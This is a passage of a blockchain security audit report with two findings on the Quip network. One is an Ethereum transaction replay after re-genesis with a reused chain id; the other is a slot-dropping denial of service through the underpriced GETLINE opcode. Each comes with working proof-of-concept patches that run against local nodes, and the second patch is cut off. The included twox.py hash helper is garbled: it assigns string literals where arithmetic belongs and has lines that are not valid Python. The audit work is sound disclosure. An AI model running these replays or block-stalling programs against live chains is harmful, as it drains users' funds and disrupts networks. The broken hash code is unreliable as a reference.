This path never builds the signed payload that native extrinsics use. The genesis hash check that protects native transactions therefore never applies, because its own validation is empty ([check\_genesis.rs:56-69](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/system/src/extensions/check_genesis.rs#L56-L69)). The runtime also builds the Ethereum extension set with an immortal era ([lib.rs:415-422](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/lib.rs#L415-422)).

Only two checks decide whether old bytes are accepted. The chain id must equal the stored id ([call.rs:82-94](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/revive/src/evm/call.rs#L82-L94)), and the nonce must equal the account's nonce ([check\_nonce.rs:70-80](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/system/src/extensions/check_nonce.rs#L70-L80)). Nothing records which Ethereum transactions have already executed.

Quip fixes the chain id per network in code. Mainnet uses `MAINNET_CHAIN_ID = 20_049` ([genesis\_config\_presets.rs:350](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/genesis_config_presets.rs#L350), [genesis\_config\_presets.rs:689](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/genesis_config_presets.rs#L689)). The testnet presets use `TESTNET_CHAIN_ID = 20_033` ([genesis\_config\_presets.rs:855](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/genesis_config_presets.rs#L855), [genesis\_config\_presets.rs:915](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/genesis_config_presets.rs#L915)).

The id lives in genesis-only storage with no setter ([evm-chain-id lib.rs:7](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/evm-chain-id/src/lib.rs#L7), [lib.rs:61](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/evm-chain-id/src/lib.rs#L61), [lib.rs:82-91](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/evm-chain-id/src/lib.rs#L82-91)). The runtime reads it for every Ethereum transaction ([configs/mod.rs:417](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/mod.rs#L417)).

As a result, every fresh genesis built from these presets gets the same chain id, while every account starts again at nonce 0. Both checks pass for each user's first old transaction. The rest follow in order, because each replay moves the nonce up by one.

| Step        | What happens                                                                                                           |
| ----------- | ---------------------------------------------------------------------------------------------------------------------- |
| Old genesis | Alice's wallet signs "pay Bob 50, nonce 0, chain 20049", and it executes.                                              |
| Restart     | A fresh genesis starts with the same chain id 20049, and every nonce is 0 again.                                       |
| New genesis | Alice's address holds funds again, from balances carried into genesis, a faucet, an exchange withdrawal or a transfer. |
| Replay      | Bob, or anyone, resubmits the old bytes. Bob is paid 50 again, Alice also pays the fee, and her nonce moves to 1.      |

The attacker needs no role, no key and no funds. The signed bytes are public in the old chain's blocks. Submission goes through the public `author_submitExtrinsic` RPC or the Ethereum RPC, and the victim's account pays the fee.

The replay is not limited to payments. An old transaction to the runtime pallets address re-dispatches its runtime call as the victim ([lib.rs:1418-1450](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/revive/src/lib.rs#L1418-L1450)), for example a transfer or a proxy grant. The attacker can also stop early, after an old approval or grant and before its later revocation, which leaves the grant active on the new chain.

This has already happened on the testnet. The Aglais genesis of 2026-09-02 (spec 117) and the current genesis of 2026-10-15 (spec 119) both store chain id 20033 with the Ethereum path enabled. The prepared `quip-testnet-relaunch` preset uses 20033 again, and a test requires it ([genesis\_config\_presets.rs:2068](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/genesis_config_presets.rs#L2068)).

Mainnet runs the same code path, and its id is just as fixed. Any mainnet re-genesis would expose every user who signed Ethereum transactions before it. Examples are a restricted beta mainnet that is later relaunched, or a restart after a failed launch. A restart that carries balances into the new genesis is the worst case, because every victim is already funded from the first block.

Native hybrid-signed transactions survive the same restart safely, because they sign the genesis hash. The audit scope lists "a signed message is accepted on the wrong chain" as something that must not happen. The upstream behavior is standard Ethereum semantics, where the chain id is the only separator between networks. The Quip-specific defect is using one chain id for more than one genesis.

#### Impact (Critical)

If a network is restarted from a fresh genesis with the same chain id, anyone can replay every user's past Ethereum transactions. Past recipients are paid again out of users' new balances, past runtime calls run again as those users, and the victims pay the fees. The likelihood on mainnet is very low, because it needs a mainnet re-genesis, but nothing in the code prevents it, and the testnet has already been restarted this way.

#### Mitigation

- Give every new genesis of any network a chain id that no earlier genesis has used, and never relaunch with 20049 or 20033. Make the chain id an explicit input of the mainnet and relaunch presets instead of a shared constant.
- Remove the 20033 fallback in [`DefaultChainId`](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/evm-chain-id/src/lib.rs#L26-30), so that a genesis missing the key cannot silently select an old id.
- For the planned testnet relaunch at [genesis\_config\_presets.rs:915](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/genesis_config_presets.rs#L915):

```diff
-        pallet_evm_chain_id::TESTNET_CHAIN_ID,
+        TESTNET_RELAUNCH_CHAIN_ID, // a new id that no earlier genesis has used
```

#### Proof of Concept

There are two PoCs, both run at commit [`28e2436e`](https://gitlab.com/quip.network/quip-validator/-/commit/28e2436e57f07057e56f25d62fb664d2714581d4), the latest `main`, which pins the polkadot-sdk fork at `d511a17` (tag `v0.3.1`).

Apply the patch below from the repository root with `git apply poc.patch`. Run the test with `cargo test -p quip-protocol-runtime --lib poc_eth_tx_replays_after_regenesis_with_same_chain_id -- --nocapture | tee poc-test.log`. Then build the node with `cargo build --release -p quip-network-node` and run `poc/localnet_regenesis_replay.sh poc-test.log`, which reads the signed bytes from the test log.

What is specific to this chain rather than upstream is the chain id handling. The chain id is a constant per network, stored at genesis with no setter, and the presets reuse it for every relaunch. Upstream Revive behaves as standard Ethereum does, where a chain id belongs to exactly one chain.

Observed result: the unit test passed for both chain ids. The localnet replay moved 50.001 UNIT (50 UNIT plus the existential deposit for the new payee account) from the victim to the attacker on both 20049 geneses, and the 20050 genesis rejected the bytes.

```diff
diff --git a/poc/acct.py b/poc/acct.py
new file mode 100644
index 0000000..f2c081d
--- /dev/null
+++ b/poc/acct.py
@@ -0,0 +1,12 @@
+# Print nonce and free balance of an AccountId32 (hex) from a local node over JSON-RPC.
+import hashlib, json, struct, sys, urllib.request
+sys.path.insert(0, sys.path[0]); from twox import twox128
+rpc, acct = sys.argv[1], bytes.fromhex(sys.argv[2])
+key = "0x" + (twox128(b"System") + twox128(b"Account") + hashlib.blake2b(acct, digest_size=16).digest() + acct).hex()
+req = urllib.request.Request(rpc, json.dumps({"jsonrpc": "2.0", "id": 1, "method": "state_getStorage", "params": [key]}).encode(), {"Content-Type": "application/json"})
+res = json.load(urllib.request.urlopen(req, timeout=10))["result"]
+if res is None:
+    print("nonce=- free=0 (account does not exist)")
+else:
+    b = bytes.fromhex(res[2:]); nonce = struct.unpack_from("<I", b, 0)[0]; free = int.from_bytes(b[16:32], "little")
+    print(f"nonce={nonce} free={free} planck ({free / 1e12:.6f} UNIT)")
diff --git a/poc/localnet_regenesis_replay.sh b/poc/localnet_regenesis_replay.sh
new file mode 100755
index 0000000..7bb71eb
--- /dev/null
+++ b/poc/localnet_regenesis_replay.sh
@@ -0,0 +1,41 @@
+#!/bin/bash
+# Localnet re-genesis replay PoC. Local only; never points at any testnet or mainnet node.
+# Three fresh geneses from the real --dev preset: A and B both use EIP-155 chain id 20049
+# (the mainnet constant) but have different genesis hashes; C uses 20050 as the fix control.
+# The same Ethereum transaction bytes, signed once by the victim, are submitted to each.
+set -u
+H=$(cd "$(dirname "$0")" && pwd)
+L=$(mktemp -d)
+BIN=${BIN:-target/release/quip-network-node}
+RPC=http://127.0.0.1:9944
+LOG=${1:?usage: poc/localnet_regenesis_replay.sh <runtime test log>}
+XT=$(grep -o 'mainnet 20049\] replayable extrinsic 0x[0-9a-f]*' "$LOG" | awk '{print $NF}')
+VICTIM=19e7e376e7c213b7e7e7e46cc70a5dd086daff2aeeeeeeeeeeeeeeeeeeeeeeee     # victim H160 || 0xEE x 12
+ATTACKER=1563915e194d8cfba1943570603f7606a3115508eeeeeeeeeeeeeeeeeeeeeeee   # attacker H160 || 0xEE x 12
+OTHER=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaeeeeeeeeeeeeeeeeeeeeeeee      # unrelated new-genesis account
+FUND=150000000000000                                                         # 150 UNIT
+
+rpc() { curl -s --max-time 10 -H 'Content-Type: application/json' -d "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"$1\",\"params\":$2}" $RPC; }
+best() { rpc chain_getHeader '[]' | python3 -c 'import json,sys; print(int(json.load(sys.stdin)["result"]["number"],16))' 2>/dev/null; }
+show() { echo "    victim:   $(python3 $H/acct.py $RPC $VICTIM)"; echo "    attacker: $(python3 $H/acct.py $RPC $ATTACKER)"; }
+wait_blocks() { local target=$(( $(best) + $1 )); for i in $(seq 1 60); do [ "$(best)" -ge "$target" ] 2>/dev/null && return; sleep 2; done; }
+
+$BIN build-spec --chain dev > $L/dev-plain.json 2>/dev/null
+python3 $H/mkspec.py $L/dev-plain.json $L/specA.json 20049 $VICTIM=$FUND
+python3 $H/mkspec.py $L/dev-plain.json $L/specB.json 20049 $VICTIM=$FUND $OTHER=$FUND
+python3 $H/mkspec.py $L/dev-plain.json $L/specC.json 20050 $VICTIM=$FUND
+
+for NET in A B C; do
+  $BIN build-spec --chain $L/spec$NET.json --raw > $L/raw$NET.json 2>/dev/null
+  echo "=== genesis $NET ($(python3 -c "import json;print(json.load(open('$L/spec$NET.json'))['genesis']['runtimeGenesis']['patch']['evmChainId'])")) ==="
+  $BIN --dev --chain $L/raw$NET.json --tmp --rpc-port 9944 --unsafe-rpc-external --rpc-methods=safe --rpc-cors=all > $L/node$NET.log 2>&1 &
+  PID=$!
+  for i in $(seq 1 60); do [ -n "$(best)" ] && [ "$(best)" -ge 1 ] 2>/dev/null && break; sleep 2; done
+  echo "  genesis hash: $(rpc chain_getBlockHash '[0]' | python3 -c 'import json,sys; print(json.load(sys.stdin)["result"])')"
+  echo "  on-chain EvmChainId.Eip155ChainId: $(rpc state_getStorage '["0x1b6c76af05d39121ddad5a7affba13ee3234a0b3162759521519ca1b35984216"]' | python3 -c 'import json,sys; r=json.load(sys.stdin)["result"]; print(int.from_bytes(bytes.fromhex(r[2:]),"little"))')"
+  echo "  before:"; show
+  echo "  author_submitExtrinsic(same signed bytes): $(rpc author_submitExtrinsic "[\"$XT\"]" | cut -c1-200)"
+  wait_blocks 3
+  echo "  after:"; show
+  kill $PID; wait $PID 2>/dev/null
+done
diff --git a/poc/mkspec.py b/poc/mkspec.py
new file mode 100644
index 0000000..6e277ac
--- /dev/null
+++ b/poc/mkspec.py
@@ -0,0 +1,19 @@
+# Build a dev chain spec patch with a chosen EIP-155 chain id and extra endowed accounts.
+# usage: mkspec.py <dev-plain.json> <out.json> <chain_id> <acct_hex>=<planck> ...
+import hashlib, json, sys
+ALPH = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
+def b58(b):
+    n = int.from_bytes(b, "big"); s = ""
+    while n: n, r = divmod(n, 58); s = ALPH[r] + s
+    return "1" * (len(b) - len(b.lstrip(b"\0"))) + s
+def ss58(acct):
+    payload = bytes([42]) + acct
+    return b58(payload + hashlib.blake2b(b"SS58PRE" + payload, digest_size=64).digest()[:2])
+src, out, chain_id = sys.argv[1], sys.argv[2], int(sys.argv[3])
+spec = json.load(open(src))
+patch = spec["genesis"]["runtimeGenesis"]["patch"]
+patch["evmChainId"]["chainId"] = chain_id
+for arg in sys.argv[4:]:
+    acct, amount = arg.split("=")
+    patch["balances"]["balances"].append([ss58(bytes.fromhex(acct)), int(amount)])
+json.dump(spec, open(out, "w"), indent=1)
diff --git a/poc/twox.py b/poc/twox.py
new file mode 100644
index 0000000..395e4f1
--- /dev/null
+++ b/poc/twox.py
@@ -0,0 +1,30 @@
+import sys,struct
+P1=0x9E3779B185EBCA87;P2=14029467366897019727;P3=1609587929392839161;P4=9650029242287828579;P5=2870177450012600261
+M=(1<<64)-1
+def rotl(x,r): return ((x<<r)|(x>>(64-r)))&M
+def rnd(acc,inp):
+    acc=(acc+inp*P2)&M; acc=rotl(acc,31); return (acc*P1)&M
+def merge(acc,val):
+    val=rnd(0,val); acc^=val; return (acc*P1+P4)&M
+def xxh64(data,seed=0):
+    n=len(data); i=0
+    if n>=32:
+        v1=(seed+P1+P2)&M; v2=(seed+P2)&M; v3=seed; v4=(seed-P1)&M
+        while i+32<=n:
+            v1=rnd(v1,struct.unpack_from('<Q',data,i)[0]); v2=rnd(v2,struct.unpack_from('<Q',data,i+8)[0])
+            v3=rnd(v3,struct.unpack_from('<Q',data,i+16)[0]); v4=rnd(v4,struct.unpack_from('<Q',data,i+24)[0]); i+=32
+        h="(rotl(v1,1)+rotl(v2,7)+rotl(v3,12)+rotl(v4,18))&M"
+        h="merge(h,v1);h=merge(h,v2);h=merge(h,v3);h=merge(h,v4)"
+    else: h="(seed+P5)&M"
+    h="(h+n)&M"
+    while i+8<=n:
+        k=rnd(0,struct.unpack_from('<Q',data,i)[0]); h^=k; h="(rotl(h,27)*P1+P4)&M;" i+=8
+    if i+4<=n:
+        h^=(struct.unpack_from('<I',data,i)[0]*P1)&M; h="(rotl(h,23)*P2+P3)&M;" i+=4
+    while i<n:
+        h^=(data[i]*P5)&M; h="(rotl(h,11)*P1)&M;" i+=1
+    h^=h>>33; h=(h*P2)&M; h^=h>>29; h=(h*P3)&M; h^=h>>32
+    return h
+def twox128(b): return struct.pack('<Q',xxh64(b,0))+struct.pack('<Q',xxh64(b,1))
+if __name__=='__main__':
+    print('0x'+''.join(twox128(a.encode()).hex() for a in sys.argv[1:]))
diff --git a/runtime/src/lib.rs b/runtime/src/lib.rs
index 51d6e8d..14ce729 100644
--- a/runtime/src/lib.rs
+++ b/runtime/src/lib.rs
@@ -1645,6 +1645,217 @@ mod tests {
             );
         });
     }
+
+    /// PoC: an Ethereum transaction signed on one incarnation of the network is
+    /// replayed by anyone on a later fresh genesis that keeps the same EIP-155
+    /// chain id. Revive turns the bare `eth_transact` straight into a signed
+    /// extrinsic for the signer's fallback account, so the genesis hash that
+    /// protects native extrinsics is never checked, and the nonce restarts at 0.
+    #[test]
+    fn poc_eth_tx_replays_after_regenesis_with_same_chain_id() {
+        use crate::genesis_config_presets::MAINNET_CHAIN_ID;
+        use frame_support::{
+            assert_ok,
+            storage::{with_transaction, TransactionOutcome},
+            traits::Currency,
+        };
+        use pallet_evm_chain_id::TESTNET_CHAIN_ID;
+        use pallet_revive::evm::{
+            Account, GenericTransaction, TransactionLegacyUnsigned, TransactionUnsigned,
+        };
+        use sp_core::{H256, U256};
+        use sp_runtime::{
+            transaction_validity::{TransactionSource, TransactionValidity},
+            DispatchError,
+        };
+
+        /// One fresh genesis. `genesis_hash` stands in for the distinct block-0
+        /// hash that every new genesis gets on a real node.
+        fn incarnation(chain_id: u64, genesis_hash: H256) -> sp_io::TestExternalities {
+            let mut genesis = RuntimeGenesisConfig::default();
+            genesis.evm_chain_id.chain_id = chain_id;
+            let mut ext = sp_io::TestExternalities::new(genesis.build_storage().unwrap());
+            ext.execute_with(|| {
+                frame_system::BlockHash::<Runtime>::insert(0, genesis_hash);
+                System::set_block_number(1);
+            });
+            ext
+        }
+
+        /// The extrinsic anyone can submit: no outer signature, just the raw bytes.
+        fn bare_eth_transact(payload: Vec<u8>) -> UncheckedExtrinsic {
+            generic::UncheckedExtrinsic::new_bare(RuntimeCall::Revive(
+                pallet_revive::Call::eth_transact { payload },
+            ))
+            .into()
+        }
+
+        /// Transaction-pool admission, discarding its state changes like the pool does.
+        fn pool_validate(xt: UncheckedExtrinsic) -> TransactionValidity {
+            sp_io::storage::start_transaction();
+            let validity = Executive::validate_transaction(
+                TransactionSource::External,
+                xt,
+                System::parent_hash(),
+            );
+            sp_io::storage::rollback_transaction();
+            validity
+        }
+
+        fn fund(who: &AccountId, amount: Balance) {
+            <Balances as Currency<AccountId>>::make_free_balance_be(who, amount);
+        }
+
+        let victim = Account::from_secret_key([0x11; 32]);
+        let attacker = Account::from_secret_key([0x22; 32]);
+        let victim_acc = victim.substrate_account();
+        let attacker_acc = attacker.substrate_account();
+        let funding = 150 * UNIT;
+        let paid = 50 * UNIT;
+        // Revive also moves the existential deposit to create the payee account.
+        let received = paid + EXISTENTIAL_DEPOSIT;
+        let wei_per_planck = U256::from(1_000_000u64); // NativeToEthRatio
+
+        let lookup = frame_system::ChainContext::<Runtime>::default();
+        let hybrid_sender = HybridPair::from_string("//Alice", None).unwrap();
+        let hybrid_acc = account_id_from_public(&hybrid_sender.public());
+
+        for (network, chain_id) in [("mainnet", MAINNET_CHAIN_ID), ("testnet", TESTNET_CHAIN_ID)] {
+            // Incarnation 1: the victim pays the attacker 50 from a wallet.
+            let (raw_tx, native_xt) =
+                incarnation(chain_id, H256::repeat_byte(0xA1)).execute_with(|| {
+                    fund(&victim_acc, funding);
+                    fund(&hybrid_acc, funding);
+                    let base_fee = Revive::evm_base_fee();
+                    let value = U256::from(paid) * wei_per_planck;
+
+                    // Wallet gas estimate (eth_estimateGas), rolled back.
+                    let estimate = with_transaction(|| {
+                        TransactionOutcome::Rollback(Ok::<_, DispatchError>(
+                            Revive::dry_run_eth_transact(
+                                GenericTransaction {
+                                    from: Some(victim.address()),
+                                    to: Some(attacker.address()),
+                                    value: Some(value),
+                                    gas_price: Some(base_fee),
+                                    ..Default::default()
+                                },
+                                Default::default(),
+                            ),
+                        ))
+                    })
+                    .unwrap()
+                    .expect("gas estimate");
+
+                    // Legacy EIP-155 transaction, as MetaMask signs it.
+                    let unsigned = TransactionLegacyUnsigned {
+                        chain_id: Some(chain_id.into()),
+                        nonce: U256::zero(),
+                        gas: estimate.eth_gas,
+                        gas_price: base_fee,
+                        to: Some(attacker.address()),
+                        value,
+                        ..Default::default()
+                    };
+                    let raw_tx = victim
+                        .sign_transaction(TransactionUnsigned::TransactionLegacyUnsigned(unsigned))
+                        .signed_payload();
+
+                    assert_ok!(Executive::apply_extrinsic(bare_eth_transact(raw_tx.clone())).unwrap());
+                    assert_eq!(Balances::free_balance(&attacker_acc), received);
+                    assert_eq!(System::account_nonce(&victim_acc), 1);
+
+                    // A native hybrid-signed extrinsic from the same incarnation, for contrast.
+                    let native_xt = signed_test_extrinsic(
+                        &hybrid_sender,
+                        hybrid_acc.clone().into(),
+                        BalancesCall::transfer_allow_death {
+                            dest: Address::Id(attacker_acc.clone()),
+                            value: paid,
+                        }
+                        .into(),
+                        0,
+                    );
+                    assert_ok!(Executive::apply_extrinsic(native_xt.clone()).unwrap());
+                    println!(
+                        "[{network} {chain_id}] incarnation 1: victim {:?} signs nonce 0, pays attacker {:?} {} UNIT",
+                        victim.address(),
+                        attacker.address(),
+                        paid / UNIT
+                    );
+                    println!(
+                        "[{network} {chain_id}] replayable extrinsic 0x{}",
+                        sp_core::hexdisplay::HexDisplay::from(&bare_eth_transact(raw_tx.clone()).encode())
+                    );
+                    (raw_tx, native_xt)
+                });
+
+            // Incarnation 2: fresh genesis, same chain id.
+            incarnation(chain_id, H256::repeat_byte(0xB2)).execute_with(|| {
+                let replay = bare_eth_transact(raw_tx.clone());
+                assert_eq!(Balances::free_balance(&attacker_acc), 0);
+                assert_eq!(System::account_nonce(&victim_acc), 0);
+
+                // Until the victim is funded again, the replay cannot get in.
+                assert_eq!(
+                    pool_validate(replay.clone()).unwrap_err(),
+                    InvalidTransaction::Payment.into()
+                );
+
+                // The victim reuses the same wallet and receives funds again.
+                fund(&victim_acc, funding);
+                fund(&hybrid_acc, funding);
+
+                // The pool now admits the old bytes from any submitter.
+                assert!(pool_validate(replay.clone()).is_ok());
+
+                // The native extrinsic from incarnation 1 fails: its signature covers the old genesis hash.
+                assert_eq!(
+                    <UncheckedExtrinsic as Checkable<frame_system::ChainContext<Runtime>>>::check(
+                        native_xt,
+                        &lookup
+                    )
+                    .unwrap_err(),
+                    InvalidTransaction::BadProof.into()
+                );
+
+                // The Ethereum transaction from incarnation 1 executes again.
+                assert_ok!(Executive::apply_extrinsic(replay.clone()).unwrap());
+                let victim_after = Balances::free_balance(&victim_acc);
+                assert_eq!(Balances::free_balance(&attacker_acc), received);
+                assert!(funding - victim_after > paid);
+                assert_eq!(System::account_nonce(&victim_acc), 1);
+                println!(
+                    "[{network} {chain_id}] incarnation 2: native replay BadProof; eth replay executed: attacker +{} planck, victim -{} planck (fee {} planck), victim nonce 0 -> 1",
+                    received,
+                    funding - victim_after,
+                    funding - victim_after - received
+                );
+
+                // Inside one incarnation the nonce does stop a second replay.
+                assert_eq!(
+                    Executive::apply_extrinsic(replay).unwrap_err(),
+                    InvalidTransaction::Stale.into()
+                );
+            });
+
+            // Control: a fresh genesis with a new chain id rejects the same bytes.
+            incarnation(chain_id + 1, H256::repeat_byte(0xC3)).execute_with(|| {
+                fund(&victim_acc, funding);
+                let replay = bare_eth_transact(raw_tx.clone());
+                assert_eq!(pool_validate(replay.clone()).unwrap_err(), InvalidTransaction::Call.into());
+                assert_eq!(
+                    Executive::apply_extrinsic(replay).unwrap_err(),
+                    InvalidTransaction::Call.into()
+                );
+                assert_eq!(Balances::free_balance(&victim_acc), funding);
+                println!(
+                    "[{network} {chain_id}] control: fresh genesis with chain id {} rejects the replay (InvalidTransaction::Call)",
+                    chain_id + 1
+                );
+            });
+        }
+    }
 }
 
 // Create the runtime by composing the FRAME pallets that were previously configured.
```

<a id="w3-008"></a>

### W3-008: Underpriced XQVM opcode `GETLINE` makes blocks overrun the slot deadline and drop slots

| Field | Value |
|---|---|
| Severity | Medium |
| Scan | wp-3 (Quip pallets and runtime construction), 2026-11-09 |
| Export file | `008-underpriced-xqvm-opcode-getline-makes-blocks-overrun-the-slo.md` |

Underpriced XQVM opcode `GETLINE` makes blocks overrun the slot deadline and drop slots

#### Summary

Every XQVM step is charged the same small amount of weight, but the `GETLINE` instruction does a lookup in a large program-built table that really costs 5 to 7 times that. The block weight limit is the only thing that keeps a block's execution inside the 4 second authoring window, and without this bug no amount of money gets past it. With `GETLINE`, an attacker fills that limit with work that really takes 5 to 7.5 seconds, so blocks miss their deadline and the chain loses about every other slot for as long as the attacker keeps paying.

#### Description

The runtime caps the work in one block by weight. A block may use 2 seconds of weight, and ordinary user transactions at most 1.5 seconds of it ([block weights](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/mod.rs#L69-87)).

This cap is what keeps blocks inside BABE's timing. In a 6 second slot the author gets 4 seconds to build a block ([node config](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/node/src/service.rs#L320-321)). It stops adding transactions after about 3.5 seconds ([deadline](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/basic-authorship/src/basic_authorship.rs#L292)) and throws the block away at 4 seconds ([discard](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/consensus/slots/src/lib.rs#L206-L235)).

Without this bug, paying more cannot break that cap. An attacker can pay to fill every block, but a full block still runs in about 1.5 seconds and is produced on time.

`pallet-xqvm` prices execution as a flat `WeightPerStep * steps` ([execute](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/xqvm/src/lib.rs#L631-636)). `WeightPerStep` is twice the measured cost of one step of a `RANGE`/`NEXT` loop, about 35.9 ns ([runtime](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/mod.rs#L521-526), [benchmark](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/xqvm/src/benchmarking.rs#L328-347)).

A flat price is only sound if no step does much more work than another. That is why xqvm charges extra steps for opcodes whose work grows with data the program controls ([metering](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/metering.rs#L18-30)).

`GETLINE` breaks that rule. It reads one coefficient from a model's `BTreeMap` but pays only the 1 base step every instruction pays ([exec\_get\_line](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/vm.rs#L2253-2267), [lookup](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/model.rs#L154-156)). The same crate charges 3 steps for this exact lookup when the grid opcodes do it ([GRID\_CELL\_STEPS](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/metering.rs#L58-67)).

```rust
// xqvm 0.4.0, src/vm.rs:2253-2267
fn exec_get_line(&mut self, pos: usize, reg: Register) -> Result<StepResult, Error> {
    let i = self.pop(pos)?;
    let grid = self.reg(reg).as_xqmx_grid() /* ... */;
    let usize_i = bounded_index(pos, i, grid.size())?;
    self.push_stack(grid.linear(usize_i), pos)?; // BTreeMap lookup, no extra steps charged
```

The program builds the table itself, up to about 419,000 entries inside the 16 MiB VM memory limit. If each entry holds the next index of a random permutation, every `GETLINE` feeds the next one. The program then does one scattered lookup per step and nothing else.

On a 16 vCPU AMD EPYC Genoa node running compiled Wasm, such a lookup took about 190 to 260 ns against the 35.9 ns it is charged.

| One block with the Normal class full | Honest heavy XQVM calls | `GETLINE` chain      |
| ------------------------------------ | ----------------------- | -------------------- |
| Weight charged                       | 1.5 s                   | 1.5 s                |
| Real execution                       | about 0.7 to 1.7 s      | about 5.1 to 7.5 s   |
| Fits the 4 s authoring window        | Yes                     | No, the slot is lost |
| Fee                                  | about 1.5 QUIP          | about 1.5 QUIP       |

So the bug is not a discount on spam. It lets the same fee buy a block that physically takes longer than the slot, which honest weight cannot do at any price.

The attacker fills each block with a small filler call and two chain calls of 19.5 million steps. The first chain ends before the 3.5 second cutoff, so the author also runs the second, and the block misses the 4 second deadline. The next slot gets an extended 8 second window and produces the block, so a single validator keeps only 1 block every 2 slots.

A failed execution keeps its full fee ([no refund on error](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/xqvm/src/lib.rs#L709)), so the program simply loops until its step limit. Discarded blocks cost the attacker nothing, because their fees are never applied.

On the repository's 3-validator `local3` network, the attacker used an ordinary non-validator account. Block production fell to 30 blocks in 81 slots, about 37 percent of normal. Validators still importing a 6 second block built on stale parents, so reorgs reached 6 blocks deep and the longest gap between blocks was 36 seconds.

#### Impact (Medium)

Any funded account can make the chain lose every other block slot on one validator, and about 63 percent of slots on a 3-validator network, for as long as it pays about 1.5 QUIP per produced block (roughly 450 QUIP per hour). The chain recovers as soon as the attacker stops.

#### Mitigation

- Charge `GETLINE` and `GETQUAD` extra steps for every read from a model. Size the charge from a maximum-size table with scattered keys, which needs on the order of 8 steps per read at today's price. Do not size it from the cache-hot 1,000-entry table the harness used for `GRID_CELL_STEPS`.
- Add `GETLINE`, `GETQUAD` and the grid scans over a maximum-size scattered table to [`examples/metering_calibration.rs`](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/examples/metering_calibration.rs#L146-180), then re-freeze the constants.
- Benchmark the worst one-step opcode (a `GETLINE` chain on a maximum-size table) next to `execute_step`. Derive `XqvmWeightPerStep` from the larger of the two, so one underpriced opcode can no longer break the block cap.

#### Proof of Concept

The patch below adds a helper test that hand-assembles the XQVM programs and signs the transactions, plus a script that runs them against a real `--dev` node in compiled Wasm, the node default. It was tested at commit [`28e2436e`](https://gitlab.com/quip.network/quip-validator/-/commit/28e2436e57f07057e56f25d62fb664d2714581d4), the latest `main`. The affected code is identical at the audit freeze `84d4075`, whose step price is about 12 percent higher, so the overrun there is about 4.5x.

Apply it from the repository root with `git apply poc.patch` and run `bash scripts/poc-xqvm-getline.sh`, which builds the release node if it is missing. It times one call of each program, then sends 10 blocks' worth of attack calls. On the EPYC machine it printed a chain call charged 0.75 s running 2.8 s (3.7 s in an earlier run) against 0.84 s for the benchmark loop, then 10 discarded proposals and 12 blocks in 22 slots.

```diff
diff --git a/runtime/tests/poc_xqvm_getline.rs b/runtime/tests/poc_xqvm_getline.rs
new file mode 100644
index 0000000..32ea68f
--- /dev/null
+++ b/runtime/tests/poc_xqvm_getline.rs
@@ -0,0 +1,249 @@
+//! PoC helper for `scripts/poc-xqvm-getline.sh` (ignored by default).
+//!
+//! Hand-assembles XQVM programs in the xqvm 0.4.0 XQBC format that
+//! `pallet-xqvm` links, and writes Alice-signed extrinsics for a running
+//! `--dev` chain. Env: POC_GENESIS (0x genesis hash), POC_OUT (dir),
+//! POC_PLAN (comma list), POC_NONCE0, POC_TIP.
+//!
+//! Plan items: `store:<prog>`, `exec:<prog>:<steps>`. Programs: `next`
+//! (the `execute_step` benchmark loop), `chain<N>` (N-entry model, then
+//! chained GETLINEs). Steps: a number, `pair` (largest limit two executes
+//! can share one block with), or `fill<S>` (fills the Normal class left
+//! over by two executes of S steps).
+
+use codec::Encode;
+use frame_support::{
